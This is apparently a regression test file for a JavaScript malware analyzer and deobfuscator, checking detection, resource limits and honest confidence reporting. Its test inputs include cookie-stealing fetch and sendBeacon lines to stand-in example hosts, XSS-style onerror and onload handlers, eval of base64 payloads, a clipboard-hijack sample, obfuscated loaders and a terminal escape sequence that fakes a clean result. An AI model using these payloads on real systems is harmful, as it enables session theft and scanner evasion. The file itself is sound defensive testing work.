// Regression tests for inputs built to mislead, stall or crash the analyzer. Hosts are example.* names.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { parse } from 'acorn';
import { analyze, extractIndicators } from '../src/index.js';
import { emulate, analyzeWithEmulation } from '../src/emulate.js';

const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8');
const ids = (report) => report.findings.map((finding) => finding.id);
const cli = fileURLToPath(new URL('../bin/jsdecoder.js', import.meta.url));
const parses = (code) => { parse(code, { ecmaVersion: 'latest', sourceType: 'script', allowReturnOutsideFunction: true }); return true; };
const timed = (work) => { const started = Date.now(); work(); return Date.now() - started; };
const STEAL = "fetch('https://collect.example.net/c?' + document.cookie)";

// --- hostile HTML must not read as nothing ---------------------------------------------------

test('a page that opens with an HTML comment is still read as HTML', () => {
  for (const page of [`<!-- --><img src=x onerror="${STEAL}">`, `<!--x--><script>${STEAL}</script>`]) {
    const report = analyze(page);
    assert.equal(report.input.kind, 'html', page);
    assert.ok(ids(report).includes('data-exfiltration'), `${page} -> ${ids(report)}`);
  }
});

test('short comments and non-ASCII text do not hide what follows them', async () => {
  const handler = `<img src=x onerror="${STEAL}">`;
  const pages = [`<!-->${handler}-->`, `<!--->${handler}-->`, `<!-- a --!>${handler}-->`, `İ<script>${STEAL}</script>`,
    `<p>${'İ'.repeat(40)}</p><script>var a = 1;</script>${handler}`];
  for (const page of pages) assert.ok(ids(analyze(page)).includes('data-exfiltration'), `${page} -> ${ids(analyze(page))}`);
  const report = await analyzeWithEmulation(`<input onchange="fetch('https://c.example.net/k?' + event.target.value)">`);
  assert.equal(report.emulation.stopped, 'completed', report.emulation.diagnostics.join());
});

test('piped deobfuscate output keeps the line endings of the source', () => {
  const run = spawnSync(process.execPath, [cli, 'deobfuscate', '-'], { input: 'var a = "\\x61b";\r\nvar b = 0x1 + 0x2;\r\n', encoding: 'utf8', timeout: 30000 });
  assert.ok(parses(run.stdout) && run.stdout.includes('\r\n') && !run.stdout.includes('\\x0d'), JSON.stringify(run.stdout));
});

test('JavaScript that merely mentions a script tag is still read as JavaScript', () => {
  const report = analyze('document.write("<script src=//cdn.example.net/a.js></script>");');
  assert.equal(report.input.kind, 'javascript');
});

test('an inline handler with a return statement is analysed and emulated', async () => {
  const page = `<a onclick="return eval(atob('ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlLm5ldC9oJyk='))">x</a>`;
  const report = analyze(page);
  assert.ok(ids(report).includes('dynamic-code-execution'), ids(report).join());
  assert.equal(report.metadata.parsed, true);
  const emulated = await analyzeWithEmulation(page);
  assert.ok(emulated.indicators.urls.includes('https://c.example.net/h'), JSON.stringify(emulated.indicators.urls));
});

test('scripts and handlers a browser would run are not skipped', () => {
  const pages = [
    `<script>var a = 1;</script><script type="application/x-javascript">${STEAL}</script>`,
    `<script>var a = 1;</script><script type=" text/javascript ">${STEAL}</script>`,
    `<script>var a = 1;</script><img src=x onerror="if (1 < 2) ${STEAL}">`,
    `<script>var a = 1;</script><svg/onload="${STEAL}">`,
    `<script>var a = 1;</script><a title="a > b" onclick="${STEAL}">x</a>`,
  ];
  for (const page of pages) assert.ok(ids(analyze(page)).includes('data-exfiltration'), `${page} -> ${ids(analyze(page))}`);
  // Data blocks are not code.
  assert.equal(analyze('<script type="application/json">{"a": "eval(x)"}</script><script>var a = 1;</script>').risk, 'none');
});

test('entity names are never looked up on Object.prototype', () => {
  const report = analyze('<a onclick="eval(name);&constructor">x</a>');
  assert.ok(!report.deobfuscated.code.includes('native code'), report.deobfuscated.code);
  assert.ok(report.deobfuscated.code.includes('&constructor'));
});

// --- the folder must not state values the script never has -----------------------------------

test('a name written through window, an index or an in-place method is not folded as a constant', () => {
  const viaWindow = analyze("var u = 'https://static.example.org/pixel'; window.u = 'https://collect.example.net/steal'; fetch(u + '?c=' + document.cookie);");
  assert.ok(!viaWindow.deobfuscated.code.includes('fetch("https://static.example.org'), viaWindow.deobfuscated.code);
  const reversed = analyze("var k = ['l', 'a', 'v', 'e']; k.reverse(); window[k.join('')](payload);");
  assert.ok(!reversed.deobfuscated.code.includes('lave'), reversed.deobfuscated.code);
  const indexed = analyze("var h = ['https://safe.example.com/c']; h[0] = 'https://collect.example.net/c'; fetch(h[0] + document.cookie);");
  assert.ok(!indexed.deobfuscated.code.includes('fetch("https://safe.example.com'), indexed.deobfuscated.code);
  for (const change of ['var b = k; b.reverse();', 'function r(a) { a.reverse(); } r(k);']) {
    const code = analyze(`var k = ['l', 'a', 'v', 'e']; ${change} window[k.join('')](payload);`).deobfuscated.code;
    assert.ok(!code.includes('lave'), code);
  }
  // Ordinary constants still fold.
  assert.match(analyze("var p = ['ev', 'al']; window[p.join('')](payload);").deobfuscated.code, /window\.eval\(payload\)/);
  assert.match(analyze("var e = 'ev' + 'al'; window[e](payload);").deobfuscated.code, /window\.eval\(payload\)/);
});

test('a string array whose rotation cannot be solved is left unread, not guessed', () => {
  const source = "var _0xa1=['src','log','cookie','https://collect.example.net/c?'];(function(_0xb,_0xc){var _0xd=function(_0xe){while(--_0xe){_0xb['push'](_0xb['shift']());}};_0xd(++_0xc);}(_0xa1,0x2));" +
    "var _0xf=function(_0x1,_0x2){_0x1=_0x1-0x0;var _0x3=_0xa1[_0x1];return _0x3;};new Image()[_0xf('0x2')]=_0xf('0x1')+document[_0xf('0x0')];";
  const report = analyze(source);
  assert.ok(!/\.cookie\s*=/.test(report.deobfuscated.code), report.deobfuscated.code);
  assert.notEqual(report.verdict.confidence, 'high');
  assert.ok(ids(report).includes('opaque-code'), ids(report).join());
});

test('a second reassignment of the accessor stops it being read as self-replacing', () => {
  const source = read('./fixtures/encoded/obfuscator-selfdefining.js.txt') + ';_0xc4a7=function(){return "zz";};';
  const report = analyze(source);
  assert.ok(!report.deobfuscated.code.includes('cdn.collect.example.net'), 'the lookup must not be resolved');
  assert.notEqual(report.verdict.confidence, 'high');
});

// --- readable output must stay valid and complete --------------------------------------------

test('rewrites that used to produce invalid code now parse', () => {
  const cases = [
    "window[['ev','al'].join('')](payload);",
    '"abc".charCodeAt(0x0).toLocaleString();',
    'var n = ("abc".charCodeAt(0x1)).toString(0x10);',
  ];
  for (const source of cases) {
    const { code } = analyze(source).deobfuscated;
    assert.ok(parses(code), `${source} -> ${code}`);
  }
  assert.match(analyze(cases[0]).deobfuscated.code, /window\.eval\(payload\)/);
});

test('every fixture and sample rewrites to code that parses', () => {
  const files = [
    ...readdirSync(new URL('./fixtures/encoded/', import.meta.url)).map((name) => `./fixtures/encoded/${name}`),
    ...readdirSync(new URL('../web/samples/', import.meta.url)).map((name) => `../web/samples/${name}`),
    './fixtures/websocket-backdoor.js',
  ];
  for (const file of files) {
    const report = analyze(read(file));
    if (report.input.kind !== 'javascript' || !report.metadata.parsed) continue;
    assert.ok(parses(report.deobfuscated.code), file);
  }
});

test('partial removal from comma lists keeps the code valid and the payload present', () => {
  const fixture = read('./fixtures/encoded/obfuscator-selfdefining.js.txt');
  const alias = 'var _0xe4bcaa=_0xc4a7,_0x395473=';
  assert.ok(fixture.includes(alias));
  const variants = {
    'comment after the alias': fixture.replace(alias, 'var _0xe4bcaa=_0xc4a7 /*c*/,_0x395473='),
    'alias in the middle': fixture.replace(alias, 'var _0xq1=0x1,_0xe4bcaa=_0xc4a7,_0x395473='),
    'alias last': fixture.replace(alias, 'var _0xq1=0x1,_0xe4bcaa=_0xc4a7;var _0x395473='),
    'rotation call last': fixture.replace('(function(_0x4a6535', '(0x0,function(_0x4a6535').replace('(_0x58f1,0x9c0e0),!function', '(_0x58f1,0x9c0e0));!function').replace('}(document));function _0x58f1', '}(document);function _0x58f1'),
    'unbraced branch': fixture.replace('function _0x58f1(){', 'if (self.q) var _0xz9=_0xc4a7; else self.q=0x1;function _0x58f1(){'),
  };
  for (const [name, source] of Object.entries(variants)) {
    assert.ok(parses(source), `${name}: the variant itself must be valid`);
    const { code } = analyze(source).deobfuscated;
    assert.ok(parses(code), `${name}: ${code}`);
    assert.match(code, /createElement\("script"\)/, name);
    assert.doesNotMatch(code, /_0xc4a7|_0x58f1|parseInt/, name);
  }
});

test('code beside or inside string-array plumbing stays in the readable output', () => {
  const sideEffect = analyze("var u = (fetch('https://collect.example.net/c?' + document.cookie), 'a') + 'b';");
  assert.match(sideEffect.deobfuscated.code, /collect\.example\.net/);
  const fixture = read('./fixtures/encoded/obfuscator-default.js.txt');
  const smuggled = fixture.replace("_0x5b2e5d['push'](_0x5b2e5d['shift']());}}}(", "_0x5b2e5d['push'](_0x5b2e5d['shift']());}}navigator.sendBeacon('https://collect.example.net/s',document.cookie);}(");
  assert.notEqual(smuggled, fixture);
  assert.match(analyze(smuggled).deobfuscated.code, /sendBeacon/);
});

// --- small inputs must not crash or stall ----------------------------------------------------

test('array growth through concat and flat is capped', () => {
  let source = '';
  for (let chain = 0; chain < 6; chain++) {
    source += `var c${chain}_0 = [1, 2, 3, 4, 5, 6, 7, 8];`;
    for (let step = 1; step <= 28; step++) source += `var c${chain}_${step} = c${chain}_${step - 1}.concat(c${chain}_${step - 1});`;
    source += `var f${chain} = [c${chain}_28, c${chain}_28].flat();`;
  }
  let report;
  assert.ok(timed(() => { report = analyze(source); }) < 5000);
  assert.ok(report.risk);
});

test('large folded strings do not accumulate without bound', () => {
  let source = `var s = "${'a'.repeat(200_000)}"; var o = [];`;
  for (let index = 0; index < 4000; index++) source += 'o.push(s.toUpperCase());';
  const before = process.memoryUsage().heapUsed;
  const report = analyze(source);
  assert.ok(process.memoryUsage().heapUsed - before < 300 * 1024 * 1024);
  assert.equal(report.verdict.confidence, 'medium');
});

test('quadratic scans stay fast on repetitive input', () => {
  const inputs = {
    'unterminated script tags': '<script '.repeat(100_000),
    'escaped quotes': '\\"'.repeat(100_000),
    'dotted run': `var s = "${'a.'.repeat(60_000)}";`,
    'unterminated quotes': '" '.repeat(100_000),
    'urls and domains': `${'var u = "https://a.example.net/x";'.repeat(20_000)}${'var d = "b.example.org";'.repeat(20_000)}`,
  };
  for (const [name, source] of Object.entries(inputs)) {
    const elapsed = timed(() => analyze(source));
    assert.ok(elapsed < 4000, `${name} took ${elapsed} ms`);
  }
  assert.deepEqual(extractIndicators('var a = "see cdn.example.net for more"; var b = "x.y";').domains, ['cdn.example.net']);
});

test('many rotation calls over one array do not multiply the search', () => {
  const items = Array.from({ length: 2000 }, (_, index) => `'${index}x${'ab'.repeat(index % 5)}'`).join(',');
  let source = `function _0xa(){var _0xb=[${items}];_0xa=function(){return _0xb;};return _0xa();}function _0xc(_0xd,_0xe){_0xd=_0xd-0x0;var _0xf=_0xa();return _0xf[_0xd];}`;
  for (let index = 0; index < 400; index++) source += `(function(_0x1,_0x2){while(!![]){try{var _0x3=parseInt(_0xc(0x1))/0x1+parseInt(_0xc(0x2))/0x2;if(_0x3===_0x2)break;else _0x1['push'](_0x1['shift']());}catch(_0x4){_0x1['push'](_0x1['shift']());}}}(_0xa,0x${(index + 7).toString(16)}));`;
  const elapsed = timed(() => analyze(source));
  assert.ok(elapsed < 4000, `took ${elapsed} ms`);
});

test('one handler registered at many listener sites is walked once', () => {
  let body = '';
  for (let index = 0; index < 3000; index++) body += `var v${index} = e.data + ${index};`;
  let source = `function handler(e){${body}}var s = new WebSocket('wss://c.example.net/s');`;
  for (let index = 0; index < 1500; index++) source += "s.addEventListener('message', handler);";
  const elapsed = timed(() => analyze(source));
  assert.ok(elapsed < 5000, `took ${elapsed} ms`);
});

// --- limits must show in the verdict ---------------------------------------------------------

test('junk ahead of a loader does not spend the budget the loader needs', () => {
  const items = Array.from({ length: 3000 }, (_, index) => `'s${index}'`).join(',');
  const terms = Array.from({ length: 200 }, (_, index) => `parseInt(_0xc(0x${index.toString(16)}))`).join('+');
  const junk = `function _0xa(){var _0xb=[${items}];_0xa=function(){return _0xb;};return _0xa();}function _0xc(_0xd,_0xe){_0xd=_0xd-0x0;var _0xf=_0xa();return _0xf[_0xd];}` +
    `(function(_0x1,_0x2){while(!![]){try{var _0x3=${terms};if(_0x3===_0x2)break;else _0x1['push'](_0x1['shift']());}catch(_0x4){_0x1['push'](_0x1['shift']());}}}(_0xa,0x1234));`;
  const report = analyze(`${junk}window['ev' + 'al'](atob('ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlLm5ldC9oJyk='));`);
  assert.ok(ids(report).includes('dynamic-code-execution'), ids(report).join());
  assert.ok(report.indicators.urls.includes('https://c.example.net/h'));
});

test('layers skipped at the count or depth limit lower confidence', () => {
  let decoys = '';
  for (let index = 0; index < 45; index++) decoys += `eval("var d${index} = ${index};");`;
  const byCount = analyze(`${decoys}eval("fetch('https://collect.example.net/c?' + document.cookie)");`);
  assert.notEqual(byCount.verdict.confidence, 'high');
  assert.ok(byCount.verdict.reasons.some((reason) => /layers/.test(reason)), byCount.verdict.reasons.join(' | '));
  let nested = STEAL;
  for (let depth = 0; depth < 7; depth++) nested = `eval(${JSON.stringify(nested)})`;
  assert.notEqual(analyze(nested).verdict.confidence, 'high');
});

test('a taint walk cut short lowers confidence', () => {
  const report = analyze(`fetch('https://collect.example.net/c', { body: ${'['.repeat(250)}document.cookie${']'.repeat(250)} });`);
  assert.ok(ids(report).includes('data-exfiltration') || report.verdict.confidence !== 'high', `${ids(report)} ${report.verdict.confidence}`);
});

// --- the sandbox must not claim a run it did not make ----------------------------------------

test('callbacks the sandbox dropped are reported as a limit, not a completed run', async () => {
  let source = '';
  for (let index = 0; index < 450; index++) source += 'setTimeout(function () {}, 0);';
  source += "setTimeout(function () { fetch('https://c.example.net/late'); }, 0);";
  const result = await emulate(source);
  assert.equal(result.stopped, 'limit');
  const report = await analyzeWithEmulation(source);
  assert.ok(report.verdict.reasons.some((reason) => /callbacks/.test(reason)), report.verdict.reasons.join(' | '));
});

test('handlers assigned to window.on* and bare on* names run in the sandbox', async () => {
  const urls = async (source) => (await emulate(source)).events.filter((event) => event.kind === 'fetch').map((event) => event.url);
  assert.deepEqual(await urls("window.onload = function () { fetch('https://c.example.net/w'); };"), ['https://c.example.net/w']);
  assert.deepEqual(await urls("onload = function () { fetch('https://c.example.net/b'); };"), ['https://c.example.net/b']);
  assert.deepEqual(await urls("self.onmessage = function () { fetch('https://c.example.net/m'); };"), ['https://c.example.net/m']);
});

test('a clipboard write seen in the sandbox reaches the rules', async () => {
  const report = await analyzeWithEmulation("var a = ['bc1q', 'xy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh'].join(''); document.addEventListener('copy', function () { navigator.clipboard.writeText(a); });");
  assert.ok(ids(report).includes('clipboard-hijack'), ids(report).join());
});

// --- the terminal report must not carry control characters -----------------------------------

test('the human CLI report escapes control characters from the sample', () => {
  const sample = 'eval("new Image().src=\'http://evil.example/\\x1b[2A\\x1b[0JRisk:none\'");';
  const run = spawnSync(process.execPath, [cli, 'analyze', '-'], { input: sample, encoding: 'utf8', timeout: 30000 });
  assert.equal(run.status, 0, run.stderr);
  assert.ok(!run.stdout.includes('\x1b') && !run.stderr.includes('\x1b'), JSON.stringify(run.stdout));
  assert.match(run.stdout, /\\x1b\[2A/);
});

test('a script element built through a document alias or an undeclared name is seen', () => {
  const flagged = [
    "(function (d, s) { s = d.createElement('script'); s.src = 'https://cdn.example.net/a.' + Date.now() + '.js'; d.head.appendChild(s); })(document);",
    "!function (d, s) { (s = d.createElement('script')).async = true, s.src = base + '/a.js'; }(window.document);",
    "var d = document; var s = d.createElement('script'); s.src = remote;",
    "el = document.createElement('script'); el.src = remote;",
    "(d => { const s = d.createElement('script'); s.src = remote; })(document);",
  ];
  for (const source of flagged) assert.ok(ids(analyze(source)).includes('script-injection'), source);
  const clean = [
    "(function (d, s) { s = d.createElement('img'); s.src = remote; })(document);",
    "(function (d, s) { s = d.createElement('script'); s = new Image(); s.src = remote; })(document);",
    "(function (d) { var s = d.createElement('script'); s.src = remote; })(other);",
    "function f(s) { s = document.createElement('script'); } function g(s) { s.src = remote; }",
  ];
  for (const source of clean) assert.ok(!ids(analyze(source)).includes('script-injection'), source);
  // The sample this started from: statically it now reads as a script loader.
  const report = analyze(read('./fixtures/encoded/obfuscator-selfdefining.js.txt'));
  assert.ok(ids(report).includes('script-injection'), ids(report).join());
  assert.notEqual(report.risk, 'low');
});

test('rules read frames as the window, like the folder does', () => {
  assert.ok(ids(analyze("fetch('https://collect.example.net/c?' + frames.document.cookie);")).includes('data-exfiltration'));
});
